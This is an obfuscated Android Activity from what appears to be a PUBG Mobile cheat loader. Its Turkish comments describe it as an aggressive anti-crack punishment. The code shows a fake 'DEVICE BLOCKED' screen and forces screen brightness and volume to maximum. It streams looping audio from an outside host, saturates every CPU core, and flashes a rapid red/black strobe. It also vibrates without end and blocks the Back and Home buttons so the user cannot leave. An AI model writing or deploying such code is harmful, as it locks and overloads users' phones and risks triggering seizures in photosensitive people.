package pubgm.loader.activity;

import android.app.Activity;
import android.app.ActivityManager;
import android.content.Context;
import android.graphics.Color;
import android.graphics.Typeface;
import android.media.AudioAttributes;
import android.media.AudioManager;
import android.media.MediaPlayer;
import android.os.Bundle;
import android.os.Vibrator;
import android.view.Gravity;
import android.view.View;
import android.view.WindowManager;
import android.view.animation.Animation;
import android.view.animation.TranslateAnimation;
import android.widget.FrameLayout;
import android.widget.TextView;
import java.io.IOException;

import org.lsposed.lsparanoid.Obfuscate;

@Obfuscate
public class sikimiem extends Activity {

    private MediaPlayer mediaPlayer;
    private boolean isRunning = true;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // 1. TAM EKRAN VE PARLAKLIK KONTROLÜ
        getWindow().setFlags(WindowManager.LayoutParams.FLAG_FULLSCREEN, WindowManager.LayoutParams.FLAG_FULLSCREEN);
        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
        
        WindowManager.LayoutParams lp = getWindow().getAttributes();
        lp.screenBrightness = 1.0f; // Ekranı sonuna kadar açar
        getWindow().setAttributes(lp);
        
        hideSystemUI();

        // 2. ARAYÜZ OLUŞTURMA (STRESE SOKAN GÖRSEL)
        FrameLayout root = new FrameLayout(this);
        root.setBackgroundColor(Color.BLACK);

        TextView scryText = new TextView(this);
        scryText.setText("CRACK ATTEMPT DETECTED\n\nDEVICE BLOCKED\nBY SYKRUCHEATS");
        scryText.setTextColor(Color.RED);
        scryText.setTextSize(32);
        scryText.setGravity(Gravity.CENTER);
        scryText.setTypeface(Typeface.DEFAULT_BOLD);

        // Şiddetli sarsıntı efekti
        Animation shake = new TranslateAnimation(-15, 15, -15, 15);
        shake.setDuration(30);
        shake.setRepeatCount(Animation.INFINITE);
        scryText.startAnimation(shake);

        root.addView(scryText);
        setContentView(root);

        // 3. AGRESİF FONKSİYONLARI BAŞLAT
        maximizeVolume();
        playMusicFromUrl("https://vipkeypanel.com/Telegram/sex.mp3");
        startHeavyLoad();
        startStrobeEffect(root);
        startInfiniteVibration();
    }

    private void maximizeVolume() {
        AudioManager audioManager = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (audioManager != null) {
            int maxVol = audioManager.getStreamMaxVolume(AudioManager.STREAM_MUSIC);
            audioManager.setStreamVolume(AudioManager.STREAM_MUSIC, maxVol, 0);
        }
    }

    private void playMusicFromUrl(String url) {
        mediaPlayer = new MediaPlayer();
        mediaPlayer.setAudioAttributes(new AudioAttributes.Builder()
                .setContentType(AudioAttributes.CONTENT_TYPE_MUSIC)
                .setUsage(AudioAttributes.USAGE_MEDIA)
                .build());
        try {
            mediaPlayer.setDataSource(url);
            mediaPlayer.setLooping(true);
            mediaPlayer.prepareAsync();
            mediaPlayer.setOnPreparedListener(mp -> {
                mp.setVolume(1.0f, 1.0f);
                mp.start();
            });
        } catch (IOException e) { e.printStackTrace(); }
    }

    private void startHeavyLoad() {
        // Tüm çekirdekleri meşgul et
        for (int i = 0; i < Runtime.getRuntime().availableProcessors(); i++) {
            new Thread(() -> {
                while (isRunning) {
                    double d = Math.tan(Math.atan(Math.random())); // CPU yükü
                    String s = "PROTECTION_ACTIVE_" + System.nanoTime(); // RAM yükü
                }
            }).start();
        }
    }

    private void startStrobeEffect(FrameLayout layout) {
        new Thread(() -> {
            boolean toggle = false;
            while (isRunning) {
                final int color = toggle ? Color.RED : Color.BLACK;
                runOnUiThread(() -> layout.setBackgroundColor(color));
                toggle = !toggle;
                try { Thread.sleep(80); } catch (Exception e) {}
            }
        }).start();
    }

    private void startInfiniteVibration() {
        Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        if (v != null && v.hasVibrator()) {
            // Rahatsız edici ritmik titreşim
            v.vibrate(new long[]{0, 200, 100, 500, 100}, 0);
        }
    }

    private void hideSystemUI() {
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY | View.SYSTEM_UI_FLAG_LAYOUT_STABLE |
                View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN |
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION | View.SYSTEM_UI_FLAG_FULLSCREEN);
    }

    // ÇIKIŞI ENGELLEMEK İÇİN OVERRIDE'LAR
    @Override
    public void onBackPressed() { /* Geri tuşu devre dışı */ }

    @Override
    protected void onUserLeaveHint() {
        // Home tuşuna basılırsa kendini tekrar öne getir
        super.onUserLeaveHint();
        ActivityManager am = (ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (am != null) {
            am.moveTaskToFront(getTaskId(), 0);
        }
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        isRunning = false;
        if (mediaPlayer != null) {
            mediaPlayer.release();
        }
        // Eğer sistem Activity'yi öldürürse titreşimi durdur
        Vibrator v = (Vibrator) getSystemService(Context.VIBRATOR_SERVICE);
        if (v != null) v.cancel();
    }
}
